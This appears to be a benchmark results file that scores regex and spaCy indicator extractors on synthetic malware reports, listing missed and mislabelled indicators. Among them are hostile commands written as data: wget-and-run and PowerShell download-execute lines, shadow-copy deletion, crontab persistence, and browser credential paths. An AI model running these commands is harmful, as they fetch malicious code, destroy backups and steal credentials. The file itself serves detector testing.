# Details per artifact

## credential_stealer_browser_log
### regex
- **missed** (16): file_path: %LOCALAPPDATA%\Google\Chrome\User Data\Local State; file_path: %LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data; file_path: %LOCALAPPDATA%\Google\Chrome\User Data\Default\Network\Cookies; file_path: %LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data; file_path: %APPDATA%\Mozilla\Firefox\Profiles\x1y2z3.default-release\logins.json; file_path: %APPDATA%\Mozilla\Firefox\Profiles\x1y2z3.default-release\key4.db; file_path: %APPDATA%\Exodus\exodus.wallet\seed.seco; api_import: CryptUnprotectData; file: passwords.txt; file: cookies.txt; file: wallets.zip; command: cmd.exe /c timeout 3 & del chromeupdate.exe; file: logins.json; file: key4.db; file: seed.seco; file: stl_8841.zip
- **extra** (0): none
- **context_wrong** (3): file: chromeupdate.exe (gold malicious, got unclear); file_path: C:\Users\Public\Documents\stl_8841.zip (gold malicious, got unclear); url: https://api.telegram.org/bot71234:AAF-synthetic/sendDocument (gold malicious, got unclear)
### spaCy
- **missed** (4): file_path: %LOCALAPPDATA%\Google\Chrome\User Data\Local State; file_path: %LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data; file_path: %LOCALAPPDATA%\Google\Chrome\User Data\Default\Network\Cookies; file_path: %LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data
- **extra** (2): file_path: %LOCALAPPDATA%\Google\Chrome\User; file_path: %LOCALAPPDATA%\Microsoft\Edge\User
- **context_wrong** (8): file: chromeupdate.exe (gold malicious, got unclear); api_import: CryptUnprotectData (gold malicious, got unclear); file: passwords.txt (gold malicious, got unclear); file: cookies.txt (gold malicious, got unclear); file: wallets.zip (gold malicious, got unclear); file_path: C:\Users\Public\Documents\stl_8841.zip (gold malicious, got unclear); url: https://api.telegram.org/bot71234:AAF-synthetic/sendDocument (gold malicious, got unclear); command: cmd.exe /c timeout 3 & del chromeupdate.exe (gold malicious, got unclear)
### merged
- **missed** (4): file_path: %LOCALAPPDATA%\Google\Chrome\User Data\Local State; file_path: %LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data; file_path: %LOCALAPPDATA%\Google\Chrome\User Data\Default\Network\Cookies; file_path: %LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Login Data
- **extra** (2): file_path: %LOCALAPPDATA%\Google\Chrome\User; file_path: %LOCALAPPDATA%\Microsoft\Edge\User
- **context_wrong** (8): file: chromeupdate.exe (gold malicious, got unclear); api_import: CryptUnprotectData (gold malicious, got unclear); file: passwords.txt (gold malicious, got unclear); file: cookies.txt (gold malicious, got unclear); file: wallets.zip (gold malicious, got unclear); file_path: C:\Users\Public\Documents\stl_8841.zip (gold malicious, got unclear); url: https://api.telegram.org/bot71234:AAF-synthetic/sendDocument (gold malicious, got unclear); command: cmd.exe /c timeout 3 & del chromeupdate.exe (gold malicious, got unclear)

## injection_runkey_report
### regex
- **missed** (7): api_import: OpenProcess; api_import: VirtualAllocEx; api_import: WriteProcessMemory; api_import: CreateRemoteThread; api_import: CreateProcessA; command: C:\Users\Public\svchost32.exe -k netsvcs; api_import: RegSetValueExA
- **extra** (0): none
- **context_wrong** (5): file: updater_loader.exe (gold malicious, got unclear); file_path: C:\Users\Public\svchost32.exe (gold malicious, got unclear); registry_key: HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Run\updater (gold malicious, got unclear); url: http://malicious-update.top/payload.bin (gold malicious, got unclear); ip_address: 192.168.56.101 (gold malicious, got unclear)
### spaCy
- **missed** (1): command: C:\Users\Public\svchost32.exe -k netsvcs
- **extra** (0): none
- **context_wrong** (8): file: updater_loader.exe (gold malicious, got unclear); api_import: OpenProcess (gold malicious, got unclear); api_import: VirtualAllocEx (gold malicious, got unclear); api_import: WriteProcessMemory (gold malicious, got unclear); api_import: CreateRemoteThread (gold malicious, got unclear); api_import: CreateProcessA (gold malicious, got unclear); url: http://malicious-update.top/payload.bin (gold malicious, got unclear); ip_address: 192.168.56.101 (gold malicious, got unclear)
### merged
- **missed** (1): command: C:\Users\Public\svchost32.exe -k netsvcs
- **extra** (0): none
- **context_wrong** (8): file: updater_loader.exe (gold malicious, got unclear); api_import: OpenProcess (gold malicious, got unclear); api_import: VirtualAllocEx (gold malicious, got unclear); api_import: WriteProcessMemory (gold malicious, got unclear); api_import: CreateRemoteThread (gold malicious, got unclear); api_import: CreateProcessA (gold malicious, got unclear); url: http://malicious-update.top/payload.bin (gold malicious, got unclear); ip_address: 192.168.56.101 (gold malicious, got unclear)

## keylogger_api_log
### regex
- **missed** (14): api_import: SetWindowsHookExA; api_import: GetAsyncKeyState; api_import: GetKeyboardState; api_import: GetForegroundWindow; api_import: GetWindowTextW; api_import: MapVirtualKeyW; api_import: ToUnicodeEx; api_import: GetClipboardData; api_import: CreateFileW; email: user@example.com; domain: smtp.mail-relay.example; email: logs@mail-relay.example; file: klg_cache.dat; domain: mail-relay.example
- **extra** (0): none
- **context_wrong** (4): file: winhelpsvc.exe (gold malicious, got unclear); file_path: C:\Users\Public\Libraries\klg_cache.dat (gold malicious, got unclear); api_import: WriteFile (gold malicious, got unclear); registry_key: HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run\WinHelpSvc (gold malicious, got unclear)
### spaCy
- **missed** (3): api_import: ToUnicodeEx; domain: smtp.mail-relay.example; domain: mail-relay.example
- **extra** (0): none
- **context_wrong** (12): file: winhelpsvc.exe (gold malicious, got unclear); api_import: SetWindowsHookExA (gold malicious, got unclear); api_import: GetAsyncKeyState (gold malicious, got unclear); api_import: GetKeyboardState (gold malicious, got unclear); api_import: GetForegroundWindow (gold malicious, got unclear); api_import: GetWindowTextW (gold malicious, got unclear); api_import: MapVirtualKeyW (gold malicious, got unclear); api_import: GetClipboardData (gold malicious, got unclear); api_import: CreateFileW (gold malicious, got unclear); file_path: C:\Users\Public\Libraries\klg_cache.dat (gold malicious, got unclear); api_import: WriteFile (gold malicious, got unclear); email: logs@mail-relay.example (gold malicious, got unclear)
### merged
- **missed** (3): api_import: ToUnicodeEx; domain: smtp.mail-relay.example; domain: mail-relay.example
- **extra** (0): none
- **context_wrong** (12): file: winhelpsvc.exe (gold malicious, got unclear); api_import: SetWindowsHookExA (gold malicious, got unclear); api_import: GetAsyncKeyState (gold malicious, got unclear); api_import: GetKeyboardState (gold malicious, got unclear); api_import: GetForegroundWindow (gold malicious, got unclear); api_import: GetWindowTextW (gold malicious, got unclear); api_import: MapVirtualKeyW (gold malicious, got unclear); api_import: GetClipboardData (gold malicious, got unclear); api_import: CreateFileW (gold malicious, got unclear); file_path: C:\Users\Public\Libraries\klg_cache.dat (gold malicious, got unclear); api_import: WriteFile (gold malicious, got unclear); email: logs@mail-relay.example (gold malicious, got unclear)

## linux_botnet_advisory
### regex
- **missed** (18): cve: CVE-2023-1389; url: http://45.142.122.88/kettle.sh; command: cd /tmp; wget http://45.142.122.88/kettle.sh; chmod +x kettle.sh; sh kettle.sh; file: kettle.sh; file: kettle.arm7; file: kettle.mips; file: kettle.x86; file_path: /var/tmp/.kettled; domain: kettle-cnc.duckdns.org; ipv6: 2001:db8:4f2a::17; url: http://cdn.kettle-update.su/b; file_path: /tmp/.kettle.pid; command: echo "*/5 * * * * /var/tmp/.kettled" | crontab -; file_path: /dev/shm/.kettle_lock; file_path: /bin/busybox; ip_address: 45.142.122.88; domain: cdn.kettle-update.su; file: .kettle.pid
- **extra** (0): none
- **context_wrong** (2): domain: google.com (gold benign, got unclear); ip_address: 8.8.8.8 (gold benign, got unclear)
### spaCy
- **missed** (5): file: kettle.arm7; file: kettle.mips; file: kettle.x86; command: echo "*/5 * * * * /var/tmp/.kettled" | crontab -; file: .kettle.pid
- **extra** (0): none
- **context_wrong** (2): domain: google.com (gold benign, got malicious); file_path: /dev/shm/.kettle_lock (gold malicious, got unclear)
### merged
- **missed** (5): file: kettle.arm7; file: kettle.mips; file: kettle.x86; command: echo "*/5 * * * * /var/tmp/.kettled" | crontab -; file: .kettle.pid
- **extra** (0): none
- **context_wrong** (2): domain: google.com (gold benign, got malicious); file_path: /dev/shm/.kettle_lock (gold malicious, got unclear)

## ransomware_note_encryption_log
### regex
- **missed** (15): file: README_RESTORE_FILES.txt; email: restore-files@protonmail.example; command: cmd.exe /c vssadmin.exe delete shadows /all /quiet; command: cmd.exe /c bcdedit /set {default} recoveryenabled No; command: wmic shadowcopy delete; api_import: CryptAcquireContextW; api_import: CryptGenKey; api_import: CryptEncrypt; api_import: FindFirstFileW; api_import: FindNextFileW; api_import: MoveFileExW; file: report.docx; file: report.docx.lockbyte; domain: protonmail.example; onion: lockbyteabcxyz2k3l.onion
- **extra** (1): file_path: C:\Users\*
- **context_wrong** (2): url: http://lockbyteabcxyz2k3l.onion/chat (gold malicious, got unclear); file_path: C:\Users\Public\README_RESTORE_FILES.txt (gold malicious, got unclear)
### spaCy
- **missed** (2): file: report.docx.lockbyte; domain: protonmail.example
- **extra** (0): none
- **context_wrong** (11): email: restore-files@protonmail.example (gold malicious, got unclear); url: http://lockbyteabcxyz2k3l.onion/chat (gold malicious, got unclear); command: cmd.exe /c vssadmin.exe delete shadows /all /quiet (gold malicious, got unclear); command: cmd.exe /c bcdedit /set {default} recoveryenabled No (gold malicious, got unclear); command: wmic shadowcopy delete (gold malicious, got unclear); api_import: CryptAcquireContextW (gold malicious, got unclear); api_import: CryptGenKey (gold malicious, got unclear); api_import: CryptEncrypt (gold malicious, got unclear); api_import: FindFirstFileW (gold malicious, got unclear); api_import: FindNextFileW (gold malicious, got unclear); api_import: MoveFileExW (gold malicious, got unclear)
### merged
- **missed** (2): file: report.docx.lockbyte; domain: protonmail.example
- **extra** (1): file_path: C:\Users\*
- **context_wrong** (11): email: restore-files@protonmail.example (gold malicious, got unclear); url: http://lockbyteabcxyz2k3l.onion/chat (gold malicious, got unclear); command: cmd.exe /c vssadmin.exe delete shadows /all /quiet (gold malicious, got unclear); command: cmd.exe /c bcdedit /set {default} recoveryenabled No (gold malicious, got unclear); command: wmic shadowcopy delete (gold malicious, got unclear); api_import: CryptAcquireContextW (gold malicious, got unclear); api_import: CryptGenKey (gold malicious, got unclear); api_import: CryptEncrypt (gold malicious, got unclear); api_import: FindFirstFileW (gold malicious, got unclear); api_import: FindNextFileW (gold malicious, got unclear); api_import: MoveFileExW (gold malicious, got unclear)

## rat_c2_beacon_log
### regex
- **missed** (6): file: result.txt; command: whoami /all; mutex: Global\RMgr_7f3a91c2; api_import: InternetOpenA; api_import: InternetConnectA; api_import: HttpSendRequestA
- **extra** (2): ip_address: 10.0.12.44; file: scr.dll
- **context_wrong** (6): url: http://cdn-sync-check.top/gate.php (gold malicious, got unclear); url: http://cdn-sync-check.top/upload.php (gold malicious, got unclear); url: http://203.0.113.91/tools/scr.dll (gold malicious, got unclear); domain: cdn-sync-check.top (gold malicious, got unclear); ip_address: 203.0.113.91 (gold malicious, got unclear); ip_address: 198.51.100.47 (gold malicious, got unclear)
### spaCy
- **missed** (1): command: whoami /all
- **extra** (1): ip_address: 10.0.12.44
- **context_wrong** (4): mutex: Global\RMgr_7f3a91c2 (gold malicious, got unclear); api_import: InternetOpenA (gold malicious, got unclear); api_import: InternetConnectA (gold malicious, got unclear); api_import: HttpSendRequestA (gold malicious, got unclear)
### merged
- **missed** (1): command: whoami /all
- **extra** (2): ip_address: 10.0.12.44; file: scr.dll
- **context_wrong** (4): mutex: Global\RMgr_7f3a91c2 (gold malicious, got unclear); api_import: InternetOpenA (gold malicious, got unclear); api_import: InternetConnectA (gold malicious, got unclear); api_import: HttpSendRequestA (gold malicious, got unclear)

## soc_ticket_triage_notes
### regex
- **missed** (9): file_path: C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe; url: https://edge-sync-update.com/api/v2/report; domain: edge-sync-update.com; command: schtasks /create /tn "MsEdgeSyncTask" /tr "C:\ProgramData\MsEdgeSync\msedgeupdate_svc.exe" /sc onlogon /rl highest; mutex: Local\MsEdgeSync_SingleInstance; hash: 3b5f1c8e9a2d7f4b6c0e1a9d8b7c6f5e; hash: 9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b; file: sync.dat; file: fin_q4.7z
- **extra** (1): file_path: C:\Program
- **context_wrong** (11): file: msedgeupdate_svc.exe (gold malicious, got unclear); file_path: C:\ProgramData\MsEdgeSync\sync.dat (gold malicious, got unclear); file: MicrosoftEdgeUpdate.exe (gold benign, got unclear); file: teams_helper.exe (gold benign, got unclear); domain: time.windows.com (gold benign, got unclear); domain: ocsp.digicert.com (gold benign, got unclear); file_path: C:\ProgramData\MsEdgeSync\msedgeupdate_svc.exe (gold malicious, got unclear); registry_key: HKCU\Software\MsEdgeSync\cfg (gold malicious, got unclear); file_path: C:\Users\jtan\AppData\Local\Temp\fin_q4.7z (gold malicious, got unclear); ip_address: 198.51.100.23 (gold malicious, got unclear); ip_address: 192.168.20.5 (gold benign, got unclear)
### spaCy
- **missed** (2): file_path: C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe; file: MicrosoftEdgeUpdate.exe
- **extra** (1): file_path: C:\Program
- **context_wrong** (4): file_path: C:\ProgramData\MsEdgeSync\sync.dat (gold malicious, got unclear); domain: edge-sync-update.com (gold malicious, got unclear); hash: 3b5f1c8e9a2d7f4b6c0e1a9d8b7c6f5e (gold malicious, got unclear); hash: 9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b (gold malicious, got unclear)
### merged
- **missed** (1): file_path: C:\Program Files (x86)\Microsoft\EdgeUpdate\MicrosoftEdgeUpdate.exe
- **extra** (1): file_path: C:\Program
- **context_wrong** (4): file_path: C:\ProgramData\MsEdgeSync\sync.dat (gold malicious, got unclear); domain: edge-sync-update.com (gold malicious, got unclear); hash: 3b5f1c8e9a2d7f4b6c0e1a9d8b7c6f5e (gold malicious, got unclear); hash: 9a8b7c6d5e4f3a2b1c0d9e8f7a6b5c4d3e2f1a0b (gold malicious, got unclear)

## ti_blog_loader_campaign
### regex
- **missed** (16): file: Invoice_Nov.iso; file: Invoice_Nov.lnk; command: powershell.exe -w hidden -ep bypass -c "iwr https://cdn-assets-sync.top/q/pine.ps1 | iex"; url: https://cdn-assets-sync.top/q/pine.ps1; url: http://185.234.72.19/dl/qpine.bin; file_path: %APPDATA%\QuietPine\qpine_host.exe; attack_technique: T1055.012; mutex: Remcos_Mutex_Inj_qp77; domain: qpine-relay.xyz; domain: cdn-assets-sync.top; ip_address: 185.234.72.19; hash: 6f1e3c0a9b27d48e5a1f0c39e2d7b6a48c1f05e9d3a7b2c6e8f4a1d0c9b3e7f2; mutex: Global\QPine_Init_5521; file_path: %APPDATA%\remcos\logs.dat; attack_technique: T1071.001; file: logs.dat
- **extra** (0): none
- **context_wrong** (7): file: pine.ps1 (gold malicious, got unclear); file_path: C:\Windows\Microsoft.NET\Framework\v4.0.30319\RegAsm.exe (gold benign, got unclear); file: RegAsm.exe (gold benign, got unclear); registry_key: HKCU\Software\Microsoft\Windows\CurrentVersion\Run\QPineUpdate (gold malicious, got unclear); ip_address: 203.0.113.140 (gold malicious, got unclear); domain: www.google.com (gold benign, got unclear); domain: login.microsoftonline.com (gold benign, got unclear)
### spaCy
- **missed** (2): file: Invoice_Nov.iso; mutex: Remcos_Mutex_Inj_qp77
- **extra** (0): none
- **context_wrong** (6): file: Invoice_Nov.lnk (gold malicious, got unclear); command: powershell.exe -w hidden -ep bypass -c "iwr https://cdn-assets-sync.top/q/pine.ps1 | iex" (gold malicious, got unclear); url: https://cdn-assets-sync.top/q/pine.ps1 (gold malicious, got unclear); domain: www.google.com (gold benign, got malicious); domain: login.microsoftonline.com (gold benign, got malicious); hash: 6f1e3c0a9b27d48e5a1f0c39e2d7b6a48c1f05e9d3a7b2c6e8f4a1d0c9b3e7f2 (gold malicious, got unclear)
### merged
- **missed** (2): file: Invoice_Nov.iso; mutex: Remcos_Mutex_Inj_qp77
- **extra** (0): none
- **context_wrong** (6): file: Invoice_Nov.lnk (gold malicious, got unclear); command: powershell.exe -w hidden -ep bypass -c "iwr https://cdn-assets-sync.top/q/pine.ps1 | iex" (gold malicious, got unclear); url: https://cdn-assets-sync.top/q/pine.ps1 (gold malicious, got unclear); domain: www.google.com (gold benign, got malicious); domain: login.microsoftonline.com (gold benign, got malicious); hash: 6f1e3c0a9b27d48e5a1f0c39e2d7b6a48c1f05e9d3a7b2c6e8f4a1d0c9b3e7f2 (gold malicious, got unclear)

